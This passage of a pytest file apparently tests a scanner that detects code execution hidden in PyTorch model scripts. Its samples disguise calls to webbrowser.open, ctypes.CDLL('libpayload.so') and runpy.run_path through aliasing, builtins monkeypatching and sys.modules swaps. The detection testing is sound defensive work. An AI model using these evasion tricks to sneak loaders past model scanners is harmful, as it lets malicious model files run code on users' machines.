        prefix = b"import webbrowser as wb\nwb = Holder\nalias = wb.open\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert "alias" not in aliases

    def test_prefix_typed_member_aliases_preserve_from_import_callable(self) -> None:
        prefix = b"from webbrowser import open as opener\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["opener"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_respect_safe_from_import(self) -> None:
        prefix = b"import webbrowser as wb\nwb.open = print\nfrom webbrowser import open as opener\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert "opener" not in aliases

    def test_prefix_typed_member_aliases_track_static_helper_restore(self) -> None:
        prefix = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            b"setattr(wb, 'open', original)\nalias = wb.open\n"
        )

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_respect_static_helper_safe_overwrite(self) -> None:
        prefix = b"import webbrowser as wb\nsetattr(wb, 'open', print)\nalias = wb.open\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert "alias" not in aliases

    @pytest.mark.parametrize(("value", "expected"), [(b"original", True), (b"print", False)])
    def test_prefix_typed_member_aliases_replay_helper_call_in_assignment(
        self,
        value: bytes,
        expected: bool,
    ) -> None:
        prefix = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            b"ignored = setattr(wb, 'open', " + value + b")\nalias = wb.open\n"
        )

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert ("alias" in aliases) is expected

    @pytest.mark.parametrize(
        "update",
        [
            b"wb.__dict__.update({'open': %s})",
            b"vars(wb).update({'open': %s})",
            b"dict.__setitem__(wb.__dict__, 'open', %s)",
        ],
    )
    @pytest.mark.parametrize(("value", "expected"), [(b"original", True), (b"print", False)])
    def test_prefix_typed_member_aliases_track_positional_mapping_update(
        self,
        update: bytes,
        value: bytes,
        expected: bool,
    ) -> None:
        prefix = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n" + update % value + b"\nalias = wb.open\n"
        )

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert ("alias" in aliases) is expected

    def test_prefix_typed_member_aliases_capture_same_line_tail_assignment(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = padding + b"import webbrowser as wb; alias = wb.open\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_resume_after_trimmed_prefix_parse(self) -> None:
        prefix = b"import webbrowser as wb\x00alias = wb.open\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_distinguish_reimported_module_identity(self) -> None:
        prefix = (
            b"import sys\nimport webbrowser as old\nold.open = print\n"
            b"sys.modules.pop('webbrowser')\nimport webbrowser as fresh\nalias = fresh.open\n"
        )

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_respect_safe_setdefault_after_delete(self) -> None:
        prefix = b"import webbrowser as wb\ndel wb.open\nwb.__dict__.setdefault('open', print)\nalias = wb.open\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert "alias" not in aliases

    def test_prefix_typed_member_aliases_replay_executing_class_body(self) -> None:
        prefix = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            b"class Restore:\n    wb.open = original\nalias = wb.open\n"
        )

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    @pytest.mark.parametrize(
        ("prefix", "expected"),
        [
            (
                b"import sys\nimport webbrowser as old\nold.open = print\n"
                b"sys.modules.pop('webbrowser')\nimport webbrowser as fresh\nalias = fresh.open\n",
                True,
            ),
            (
                b"import webbrowser as wb\ndel wb.open\nwb.__dict__.setdefault('open', print)\nalias = wb.open\n",
                False,
            ),
            (
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"class Restore:\n    wb.open = original\nalias = wb.open\n",
                True,
            ),
        ],
    )
    def test_scan_model_replays_prefix_member_state_across_split(
        self,
        prefix: bytes,
        expected: bool,
    ) -> None:
        call_padding = _priority_snippet_padding(b"# gap\n")
        source = b"\x00\xff" + prefix + call_padding + b"alias('https://example.invalid')\n"

        assert ("Web browser launch detected" in _execution_patterns(source)) is expected

    def test_prefix_typed_aliases_discover_deterministic_indented_tail_import(self) -> None:
        _assert_late_prefix_typed_alias(b"if True:\n    import webbrowser as wb\nalias = wb.open\n")

    @pytest.mark.parametrize(
        ("initial_state", "class_body", "expected"),
        [
            (
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n",
                b"    wb.open = original\n",
                True,
            ),
            (b"import webbrowser as wb\n", b"    wb.open = print\n", False),
        ],
    )
    def test_prefix_typed_member_aliases_continue_class_body_split_at_window(
        self,
        initial_state: bytes,
        class_body: bytes,
        expected: bool,
    ) -> None:
        class_header = b"class Restore:\n"
        header_bytes_before_window = 3
        padding_size = (
            jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES
            - len(initial_state)
            - header_bytes_before_window
        )
        prefix = b"#" * (padding_size - 1) + b"\n" + initial_state + class_header + class_body + b"alias = wb.open\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(
            prefix,
            jit_script_module._typed_import_aliases(prefix),
        )

        assert ("alias" in aliases) is expected

    @pytest.mark.parametrize(
        ("initial_state", "class_body", "should_detect"),
        [
            (
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n",
                b"    wb.open = original\n",
                True,
            ),
            (b"import webbrowser as wb\n", b"    wb.open = print\n", False),
        ],
    )
    def test_scan_model_continues_class_body_split_at_prefix_window(
        self,
        initial_state: bytes,
        class_body: bytes,
        should_detect: bool,
    ) -> None:
        class_header = b"class Restore:\n"
        header_bytes_before_window = 3
        padding_size = (
            jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES
            - len(initial_state)
            - header_bytes_before_window
        )
        prefix = b"#" * (padding_size - 1) + b"\n" + initial_state + class_header + class_body + b"alias = wb.open\n"
        call_padding = _priority_snippet_padding(b"# gap\n")
        source = b"\x00\xff" + prefix + call_padding + b"alias('https://example.invalid')\n"

        assert ("Web browser launch detected" in _execution_patterns(source)) is should_detect

    def test_prefix_typed_aliases_ignore_unexecuted_indented_tail_import(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = padding + b"if False:\n    import webbrowser as wb\nalias = wb.open\n"

        typed_aliases = jit_script_module._typed_import_aliases(prefix)
        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

        assert "wb" not in typed_aliases
        assert "alias" not in aliases

    def test_prefix_typed_aliases_keep_deterministic_tail_import_before_malformed_line(self) -> None:
        _assert_late_prefix_typed_alias(b"if True:\n    import webbrowser as wb\nalias = wb.open\nif True print(\n")

    def test_prefix_typed_aliases_drop_with_item_rebind_before_capture(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import webbrowser as wb\n" + padding + b"with manager() as wb:\n    pass\nalias = wb.open\n"

        typed_aliases = jit_script_module._typed_import_aliases(prefix)
        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

        assert "wb" not in typed_aliases
        assert "alias" not in aliases

    def test_prefix_builtins_aliases_drop_destructured_loop_target(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import builtins as bi\n" + padding + b"for (bi,) in items:\n    pass\n"

        aliases = jit_script_module._builtins_import_alias_state(prefix)[0]

        assert "bi" not in aliases

    def test_prefix_builtins_aliases_drop_loop_target_before_malformed_line(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import builtins as bi\n" + padding + b"for (bi,) in items:\n    pass\nif True print(\n"

        aliases = jit_script_module._builtins_import_alias_state(prefix)[0]

        assert "bi" not in aliases

    def test_prefix_builtins_alias_state_tracks_shadowed_canonical_name(self) -> None:
        aliases, shadowed = jit_script_module._builtins_import_alias_state(b"builtins = Holder\n")

        assert aliases == frozenset()
        assert shadowed == frozenset({"builtins"})

    def test_prefix_builtins_aliases_ignore_lazy_walrus_rebind(self) -> None:
        prefix = b"import builtins as bi\ncallback = lambda: (bi := None)\n"

        aliases = jit_script_module._builtins_import_alias_state(prefix)[0]

        assert "bi" in aliases

    def test_compact_replay_calls_inherited_typed_alias_without_print(self) -> None:
        inherited_aliases = {"alias": frozenset({("webbrowser", "open", False)})}

        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "alias('https://example.invalid')\n",
            inherited_typed_member_aliases=inherited_aliases,
        )

        assert suppressed == set()
        assert high_risk == {("webbrowser.open", "S109")}

    def test_compact_replay_accepts_inherited_builtins_print_alias(self) -> None:
        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "import webbrowser as wb\nwb.open = bi.print\nwb.open('safe')\n",
            inherited_builtins_aliases=frozenset({"bi"}),
        )

        assert suppressed == {("webbrowser.open", "S109")}
        assert high_risk == set()

    def test_compact_replay_does_not_trust_shadowed_inherited_builtins_name(self) -> None:
        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "import webbrowser as wb\nwb.open = builtins.print\nwb.open('https://example.invalid')\n",
            inherited_shadowed_builtins_aliases=frozenset({"builtins"}),
        )

        assert suppressed == set()
        assert high_risk == {("webbrowser.open", "S109")}

    def test_compact_replay_uses_inherited_builtins_alias_for_setattr_restore(self) -> None:
        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "import builtins\nimport webbrowser as wb\n"
            "original = wb.open\nwb.open = print\n"
            "builtins.setattr = bi.setattr\n"
            "setattr(builtins, 'print', original)\n"
            "wb.open = bi.print\nwb.open('https://example.invalid')\n",
            inherited_builtins_aliases=frozenset({"bi"}),
        )

        assert suppressed == set()
        assert high_risk == {("webbrowser.open", "S109")}

    def test_compact_replay_accepts_safe_inherited_builtins_setattr_restore(self) -> None:
        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "import builtins\nimport webbrowser as wb\n"
            "builtins.setattr = bi.setattr\n"
            "setattr(builtins, 'print', print)\n"
            "wb.open = bi.print\nwb.open('safe')\n",
            inherited_builtins_aliases=frozenset({"bi"}),
        )

        assert suppressed == {("webbrowser.open", "S109")}
        assert high_risk == set()

    def test_compact_replay_ignores_typed_alias_defined_only_in_safe_uncertain_branch(self) -> None:
        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "if condition:\n    import webbrowser as wb\n    wb.open = print\nwb.open('safe')\n"
        )

        assert suppressed == set()
        assert high_risk == set()

    def test_compact_replay_keeps_preexisting_typed_alias_across_uncertain_safe_overwrite(self) -> None:
        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "import webbrowser as wb\nif condition:\n    wb.open = print\nwb.open('https://example.invalid')\n"
        )

        assert suppressed == set()
        assert high_risk == {("webbrowser.open", "S109")}

    @pytest.mark.parametrize(("class_value", "expected"), [("original", True), ("print", False)])
    def test_compact_replay_visits_class_body_in_uncertain_branch(
        self,
        class_value: str,
        expected: bool,
    ) -> None:
        suppressed, high_risk = jit_script_module._compact_snippet_typed_print_overwrite_replay(
            "import builtins\nimport webbrowser as wb\noriginal = wb.open\n"
            "if condition:\n"
            "    class Holder:\n"
            f"        builtins.print = {class_value}\n"
            "wb.open = builtins.print\nwb.open('https://example.invalid')\n"
        )

        assert (("webbrowser.open", "S109") in high_risk) is expected
        assert (("webbrowser.open", "S109") in suppressed) is (not expected)

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import sys\nimport webbrowser as wb\nflag = len(sys.argv) > 1\n"
                b"original = wb.open\nwb.open = print\n"
                b"if flag:\n    setattr = print\n"
                b"setattr(wb, 'open', original)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import sys, builtins\nimport webbrowser as wb\nflag = len(sys.argv) > 1\n"
                b"original = wb.open\nwb.open = print\n"
                b"if flag:\n    builtins.setattr = print\n"
                b"setattr(wb, 'open', original)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import sys\nimport ctypes as c\nflag = len(sys.argv) > 1\n"
                b"original = c.CDLL\nc.CDLL = print\n"
                b"if flag:\n    dict = print\n"
                b"dict.__setitem__(c.__dict__, 'CDLL', original)\nc.CDLL('libpayload.so')\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_tracks_mutation_through_uncertain_helper(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("source", "unexpected_pattern"),
        [
            (
                b"import sys\nimport webbrowser as wb\nflag = len(sys.argv) > 1\nwb.open = print\n"
                b"if flag:\n    setattr = print\nelse:\n    setattr = print\n"
                b"setattr(wb, 'open', wb.open)\nwb.open('safe')\n",
                "Web browser launch detected",
            ),
            (
                b"import sys\nimport ctypes as c\nflag = len(sys.argv) > 1\nc.CDLL = print\n"
                b"if flag:\n    dict = print\nelse:\n    dict = print\n"
                b"dict.__setitem__(c.__dict__, 'CDLL', c.CDLL)\nc.CDLL('safe')\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_ignores_mutation_through_definitely_shadowed_helper(
        self,
        source: bytes,
        unexpected_pattern: str,
    ) -> None:
        assert unexpected_pattern not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("helper_shadow", "safe_overwrite"),
        [
            (b"setattr = print", b"setattr(wb, 'open', print)"),
            (b"dict = print", b"dict.__setitem__(wb.__dict__, 'open', print)"),
        ],
    )
    def test_scan_model_does_not_trust_safe_write_through_uncertain_helper(
        self,
        helper_shadow: bytes,
        safe_overwrite: bytes,
    ) -> None:
        source = (
            b"import sys\nimport webbrowser as wb\nflag = len(sys.argv) > 1\n"
            b"if flag:\n    " + helper_shadow + b"\n" + safe_overwrite + b"\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    def test_scan_model_ignores_rebound_inherited_eager_builtin_alias(self) -> None:
        source = _padded_source(
            b"\x00\xffimport builtins as bi\nimport webbrowser as wb\n",
            b"class Lazy:\n    @staticmethod\n    def list(values):\n        return values\n"
            b"bi = Lazy\noriginal = wb.open\nwb.open = print\n"
            b"(bi.list((opener := original) for _ in [0]), opener('safe'))\n",
        )

        assert "Web browser launch detected" not in _execution_patterns(source)

    def test_scan_model_ignores_rebound_inherited_typed_alias(self) -> None:
        source = _padded_source(
            b"\x00\xffimport builtins as bi\nimport webbrowser as wb\n",
            b"class Holder:\n    open = print\nwb = Holder\noriginal = wb.open\nwb.open = print\n"
            b"(bi.list((opener := original) for _ in [0]), opener('safe'))\n",
        )

        assert "Web browser launch detected" not in _execution_patterns(source)

    @pytest.mark.parametrize("target", [b"(captured,)", b"[captured]"])
    def test_scan_model_rejects_destructured_rebind_of_safe_print_alias(self, target: bytes) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\n"
            b"captured = builtins.print\n" + target + b" = (wb.open,)\n"
            b"wb.open = captured\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "mutation",
        [
            b"builtins.print = input",
            b"builtins.__dict__['print'] = input",
            b"setattr(builtins, 'print', input)",
        ],
    )
    def test_scan_model_ignores_print_mutation_through_rebound_builtins_name(self, mutation: bytes) -> None:
        source = (
            b"import builtins\nimport builtins as bi\nimport webbrowser as wb\n"
            b"class Holder:\n    pass\n"
            b"builtins = Holder\n" + mutation + b"\nwb.open = bi.print\nwb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "target",
        [
            b"builtins.print",
            b"builtins.__dict__['print']",
        ],
    )
    def test_scan_model_rejects_uncertain_mutated_builtin_print(self, target: bytes) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\n"
            b"original = wb.open\n"
            b"if condition:\n    " + target + b" = original\n"
            b"wb.open = builtins.print\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "mutation",
        [
            b"builtins.__dict__.update(updates)",
            b"builtins.__dict__ |= updates",
        ],
    )
    def test_scan_model_rejects_dynamic_builtin_print_mapping_update(self, mutation: bytes) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\n"
            b"original = wb.open\nupdates = {'print': original}\n"
            + mutation
            + b"\nwb.open = builtins.print\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "rebind",
        [
            b"if condition:\n    bi = Holder\n",
            b"from contextlib import nullcontext\nwith nullcontext(Holder) as bi:\n    pass\n",
            b"match Holder:\n    case bi:\n        pass\n",
            b"(bi := Holder)\n",
        ],
    )
    def test_scan_model_rejects_uncertain_rebound_builtins_alias(self, rebind: bytes) -> None:
        source = (
            b"import builtins as bi\nimport webbrowser as wb\n"
            b"class Holder:\n    print = input\n" + rebind + b"wb.open = bi.print\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "restore",
        [
            b"wb.open = original",
            b"wb.__dict__['open'] = original",
        ],
    )
    def test_scan_model_invalidates_safe_member_after_uncertain_restore(self, restore: bytes) -> None:
        source = (
            b"import webbrowser as wb\n"
            b"original = wb.open\n"
            b"wb.open = print\n"
            b"if condition:\n    " + restore + b"\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "safe_write",
        [
            b"wb.open = print",
            b"wb.__dict__['open'] = print",
        ],
    )
    def test_scan_model_preserves_safe_member_after_uncertain_safe_write(self, safe_write: bytes) -> None:
        source = b"import webbrowser as wb\nwb.open = print\nif condition:\n    " + safe_write + b"\nwb.open('safe')\n"

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "targets",
        [
            b"(print, wb.open)",
            b"[print, wb.open]",
            b"(print, wb.__dict__['open'])",
        ],
    )
    def test_scan_model_accepts_uncertain_destructured_safe_print_write(self, targets: bytes) -> None:
        source = (
            b"import webbrowser as wb\nwb.open = print\n"
            b"if condition:\n    " + targets + b" = (input, print)\n"
            b"wb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "target",
        [
            b"wb.open",
            b"wb.__dict__['open']",
        ],
    )
    def test_scan_model_accepts_branch_local_typed_member_restoration(self, target: bytes) -> None:
        source = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            b"if condition:\n    " + target + b" = original\n    " + target + b" = print\n"
            b"wb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    def test_scan_model_keeps_all_uncertain_imported_callable_identities(self) -> None:
        source = (
            b"from webbrowser import open as opener\n"
            b"from ctypes import CDLL as loader\n"
            b"import webbrowser as wb\nimport ctypes as c\n"
            b"wb.open = print\nc.CDLL = print\n"
            b"if condition:\n    opener = loader\n"
            b"opener('payload')\n"
        )

        findings = JITScriptDetector().scan_model(source, "pytorch", "payload.py")
        patterns = {finding.pattern for finding in findings if finding.type == "code_execution_pattern"}

        assert "Web browser launch detected" in patterns
        assert "Native library loading detected" in patterns

    @pytest.mark.parametrize(
        "restore",
        [
            b"class C:\n    wb.open = original\n    wb.open('https://example.invalid')\n    wb = object()\n",
            b"wb.__setattr__('open', original)\nwb.open('https://example.invalid')\n",
            b"object.__setattr__(wb, 'open', original)\nwb.open('https://example.invalid')\n",
            b"del wb.open\nwb.__dict__.setdefault('open', original)\nwb.open('https://example.invalid')\n",
        ],
    )
    def test_scan_model_keeps_typed_calls_after_order_sensitive_restores(self, restore: bytes) -> None:
        source = b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n" + restore

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("comprehension", "should_detect"),
        [
            (b"[wb.__dict__.update(open=print) for _ in [0]]", False),
            (b"[wb.__dict__.update(open=print) for _ in []]", True),
            (b"[wb.__dict__.update(open=print) for _ in [0] if False]", True),
        ],
    )
    def test_scan_model_replays_only_definitely_executed_comprehension_typed_write(
        self,
        comprehension: bytes,
        should_detect: bool,
    ) -> None:
        source = b"import webbrowser as wb\n" + comprehension + b"\nwb.open('https://example.invalid')\n"

        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(("restored_attribute", "should_detect"), [(b"print", False), (b"input", True)])
    def test_scan_model_tracks_direct_builtin_print_restoration(
        self,
        restored_attribute: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"import builtins, webbrowser as wb\nprint = object()\nprint = builtins."
            + restored_attribute
            + b"\nwb.open = print\nwb.open('https://example.invalid')\n"
        )

        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        "replacement",
        [
            b"sys.modules['webbrowser'] = replacement\n",
            b"sys.modules.update({'webbrowser': replacement})\n",
            b"sys.modules |= {'webbrowser': replacement}\n",
            b"sys.modules[module_name] = replacement\n",
            b"sys.modules.update(replacements)\n",
        ],
    )
    def test_scan_model_invalidates_typed_cache_after_sys_modules_replacement(self, replacement: bytes) -> None:
        source = (
            b"import webbrowser as wb, sys\noriginal = wb.open\nwb.open = print\n"
            b"replacement = type(sys)('webbrowser')\nreplacement.open = original\n"
            + replacement
            + b"import webbrowser as fresh\nfresh.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "replacement",
        [
            b"sys.modules['runpy'] = replacement\n",
            b"sys.modules.update({'runpy': replacement})\n",
            b"sys.modules.__setitem__('runpy', replacement)\n",
            b"sys.modules |= {'runpy': replacement}\n",
            b"sys.modules[module_name] = replacement\n",
            b"sys.modules.update(replacements)\n",
        ],
    )
    def test_scan_model_invalidates_runpy_cache_after_sys_modules_replacement(self, replacement: bytes) -> None:
        source = (
            b"import runpy as rp, sys\noriginal = rp.run_path\nrp.run_path = print\n"
            b"replacement = type(sys)('runpy')\nreplacement.run_path = original\n"
            + replacement
            + b"import runpy as fresh\nfresh.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "mutation",
        [
            b"sys.modules.setdefault('runpy', replacement)\n",
            b"sys.modules['other'] = replacement\n",
            b"sys.modules.update({'other': replacement})\n",
        ],
    )
    def test_scan_model_preserves_runpy_cache_across_unrelated_sys_modules_write(self, mutation: bytes) -> None:
        source = (
            b"import runpy as rp, sys\nrp.run_path = print\n"
            b"replacement = type(sys)('runpy')\nreplacement.run_path = original\n"
            + mutation
            + b"import runpy as fresh\nfresh.run_path('safe')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("middle", "should_detect"),
        [
            (b"wb.__dict__.update(**maybe_original)\n", True),
            (b"wb.__dict__[member_name] = original\n", True),
            (b"wb.__dict__.__setitem__(member_name, original)\n", True),
            (b"wb.__dict__ |= maybe_original\n", True),
            (b"wb.__dict__.update(other=original)\n", False),
        ],
    )
    def test_scan_model_invalidates_typed_delete_proof_after_mapping_update(
        self,
        middle: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"import webbrowser as wb\noriginal = wb.open\ndel wb.open\n"
            + middle
            + b"wb.__dict__.setdefault('open', print)\nwb.open('https://example.invalid')\n"
        )
        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        ("middle", "should_detect"),
        [
            (b"rp.__dict__.update(**maybe_original)\n", True),
            (b"rp.__dict__[member_name] = original\n", True),
            (b"rp.__dict__.__setitem__(member_name, original)\n", True),
            (b"rp.__dict__ |= maybe_original\n", True),
            (b"rp.__dict__.update(other=original)\n", False),
        ],
    )
    def test_scan_model_invalidates_runpy_delete_proof_after_mapping_update(
        self,
        middle: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"import runpy as rp\noriginal = rp.run_path\ndel rp.run_path\n"
            + middle
            + b"rp.__dict__.setdefault('run_path', print)\nrp.run_path('payload.py')\n"
        )
        assert ("Dynamic module execution detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        ("expression", "should_detect"),
        [
            (b"(setattr(wb, 'open', print), wb.open('safe'))\n", False),
            (b"(wb.open('https://example.invalid'), setattr(wb, 'open', print))\n", True),
        ],
    )
    def test_scan_model_orders_typed_writes_and_calls_within_expression(
        self,
        expression: bytes,
        should_detect: bool,
    ) -> None:
        source = b"import webbrowser as wb\n" + expression

        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        ("prefix", "assignment", "expected_pattern"),
        [
            (
                b"import webbrowser as module\n",
                b"module.open, print = print, eval\nmodule.open('safe')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy as module\n",
                b"module.run_path, print = print, eval\nmodule.run_path('safe')\n",
                "Dynamic module execution detected",
            ),
        ],
    )
    def test_scan_model_preserves_rhs_print_in_simultaneous_assignment(
        self,
        prefix: bytes,
        assignment: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern not in _execution_patterns(prefix + assignment, "payload.py")

    @pytest.mark.parametrize(
        "deletion",
        [
            b"delattr(wb, 'open')\n",
            b"wb.__delattr__('open')\n",
            b"object.__delattr__(wb, 'open')\n",
        ],
    )
    def test_scan_model_tracks_typed_delattr_before_setdefault_restore(self, deletion: bytes) -> None:
        source = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            + deletion
            + b"wb.__dict__.setdefault('open', original)\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("prefix", "member", "expected_pattern"),
        [
            (b"import webbrowser as module\n", b"open", "Web browser launch detected"),
            (b"import runpy as module\n", b"run_path", "Dynamic module execution detected"),
        ],
    )
    def test_scan_model_tracks_mapping_clear_before_setdefault_restore(
        self,
        prefix: bytes,
        member: bytes,
        expected_pattern: str,
    ) -> None:
        source = (
            prefix
            + b"original = module."
            + member
            + b"\nmodule."
            + member
            + b" = print\nmodule.__dict__.clear()\nmodule.__dict__.setdefault('"
            + member
            + b"', original)\nmodule."
            + member
            + b"('payload')\n"
        )

        assert expected_pattern in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "middle",
        [
            b"wb.open('safe')\nwb.open = original\n",
            b"choice = 1 if flag else 2\nwb.open('safe')\n",
            b"[value for value in (wb.__dict__.update(open=print) or [1])]\nwb.open('safe')\n",
        ],
    )
    def test_scan_model_preserves_ordered_typed_safe_calls(self, middle: bytes) -> None:
        source = b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n" + middle

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("deletion", "should_detect"),
        [
            (b"flag and rp.__dict__.pop('run_path', None)\n", True),
            (b"flag and rp.__dict__.__delitem__('run_path')\n", True),
            (b"remove = rp.__dict__.pop\nflag and remove('run_path', None)\n", True),
            (b"flag and dict.pop(rp.__dict__, 'run_path', None)\n", True),
            (b"remove = dict.pop\nflag and remove(rp.__dict__, 'run_path', None)\n", True),
            (
                b"import builtins\nremove = builtins.dict.pop\nflag and remove(rp.__dict__, 'run_path', None)\n",
                True,
            ),
            (b"rp.__dict__.pop('run_path', None)\n", False),
        ],
    )
    def test_scan_model_requires_unconditional_delete_before_safe_setdefault(
        self,
        deletion: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"import runpy as rp\nflag = False\n"
            + deletion
            + b"rp.__dict__.setdefault('run_path', print)\nrp.run_path('payload.py')\n"
        )

        assert ("Dynamic module execution detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        "source",
        [
            (b"import runpy as rp\nif False:\n    rp = object()\nrp.run_path = print\nrp.run_path('safe')\n"),
            (b"import runpy as rp\nrp.run_path = print\nimport runpy as other\nrp.run_path('safe')\n"),
            (
                b"import runpy as rp\nrp.run_path = print\n"
                b"class Safe:\n    @staticmethod\n    def reload(value):\n        pass\n"
                b"Safe.reload(rp)\nrp.run_path('safe')\n"
            ),
            (
                b"import runpy\nfrom importlib import reload as refresh\nrunpy.run_path = print\n"
                b"(refresh := print)\nrefresh(runpy)\nrunpy.run_path('safe')\n"
            ),
            (
                b"import runpy\nfrom importlib import reload as refresh\nrunpy.run_path = print\n"
